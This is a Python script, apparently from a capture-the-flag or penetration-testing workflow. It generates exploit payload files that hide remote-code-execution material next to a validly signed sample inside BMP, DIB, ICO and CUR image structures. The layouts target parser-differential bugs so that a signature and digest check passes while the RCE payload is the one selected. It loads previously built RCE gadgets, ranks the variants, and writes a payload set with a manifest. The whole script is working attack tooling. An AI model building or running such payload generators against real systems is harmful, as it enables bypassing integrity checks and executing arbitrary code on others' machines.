#!/usr/bin/env python3
"""Build a compact queue for BMP / ICO parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-bmp-ico-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown BMP/ICO value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def dib_image(payload: bytes, width: int = 1, bit_count: int = 24) -> bytes:
    row_size = ((width * bit_count + 31) // 32) * 4
    height = max(1, (len(payload) + row_size - 1) // row_size)
    image_size = row_size * height
    pixels = payload.ljust(image_size, b"\x00")
    return struct.pack("<IiiHHIIiiII", 40, width, height, 1, bit_count, 0, image_size, 2835, 2835, 0, 0) + pixels


def bmp_blob(payload: bytes, gap: bytes = b"", trailing: bytes = b"", magic: bytes = b"BM") -> bytes:
    dib = dib_image(payload)
    off_bits = 14 + 40 + len(gap)
    file_size = off_bits + len(dib) - 40 + len(trailing)
    header = magic + struct.pack("<IHHI", file_size, 0, 0, off_bits)
    return header + dib[:40] + gap + dib[40:] + trailing


def ico_blob(images: list[tuple[int, int, bytes]], kind: int = 1, trailing: bytes = b"") -> bytes:
    directory = bytearray()
    data = bytearray()
    offset = 6 + 16 * len(images)
    for width, height, image in images:
        width_byte = width if 0 < width < 256 else 0
        height_byte = height if 0 < height < 256 else 0
        directory.extend(struct.pack("<BBBBHHII", width_byte, height_byte, 0, 0, 1, 32, len(image), offset + len(data)))
        data.extend(image)
    return struct.pack("<HHH", 0, kind, len(images)) + bytes(directory) + bytes(data) + trailing


def png_like(payload: bytes) -> bytes:
    return b"\x89PNG\r\n\x1a\n" + payload


def make_image_container(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    texts = [fields_text(group, value_mode) for group in groups]
    if container_kind == "bmp_pixel_data":
        return bmp_blob(b"\n".join(texts))
    if container_kind == "bmp_gap_then_pixels":
        first = texts[:1] or [b""]
        rest = b"\n".join(texts[1:] or texts[:1])
        return bmp_blob(rest, gap=first[0])
    if container_kind == "bmp_trailing_blob":
        first = texts[:1] or [b""]
        rest = b"\n".join(texts[1:] or texts[:1])
        return bmp_blob(first[0], trailing=rest)
    if container_kind == "dib_only":
        return b"".join(dib_image(text) for text in texts)
    if container_kind == "bmp_concatenated":
        return b"".join(bmp_blob(text) for text in texts)
    if container_kind == "ico_bmp_entries":
        return ico_blob([(16 + idx, 16 + idx, dib_image(text)) for idx, text in enumerate(texts)])
    if container_kind == "ico_duplicate_sizes":
        return ico_blob([(32, 32, dib_image(text)) for text in texts])
    if container_kind == "ico_png_entries":
        return ico_blob([(24 + idx, 24 + idx, png_like(text)) for idx, text in enumerate(texts)])
    if container_kind == "ico_trailing_blob":
        first = texts[:1] or [b""]
        rest = b"\n".join(texts[1:] or texts[:1])
        return ico_blob([(32, 32, dib_image(first[0]))], trailing=rest)
    if container_kind == "ico_concatenated":
        first = ico_blob([(16, 16, dib_image(texts[0] if texts else b""))])
        rest = ico_blob([(32 + idx, 32 + idx, dib_image(text)) for idx, text in enumerate(texts[1:] or texts[:1])])
        return first + rest
    if container_kind == "cur_bmp_entries":
        return ico_blob([(16 + idx, 16 + idx, dib_image(text)) for idx, text in enumerate(texts)], kind=2)
    raise ValueError(f"unknown BMP/ICO container kind {container_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"ico_duplicate_sizes", "ico_bmp_entries", "bmp_concatenated", "bmp_gap_then_pixels"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 1400
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_image_container(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = [
        "bmp_pixel_data",
        "bmp_gap_then_pixels",
        "bmp_trailing_blob",
        "dib_only",
        "bmp_concatenated",
        "ico_bmp_entries",
        "ico_duplicate_sizes",
        "ico_png_entries",
        "ico_trailing_blob",
        "ico_concatenated",
        "cur_bmp_entries",
    ]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "image_valid_then_rce_entries", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "image_rce_then_valid_entries", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "image_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "image_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest)], [("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "image_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest)], [(payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "image_full_inner_valid_then_rce_entries", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "image_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "image_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner)], [("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "image_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner)], [("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_bmp_ico_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_bmp_ico",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in BMP/DIB pixels, BMP gaps/trailers, and ICO/CUR image-entry data to target image parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_bmp_ico_rank"] = idx
        rec["inner_bmp_ico_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
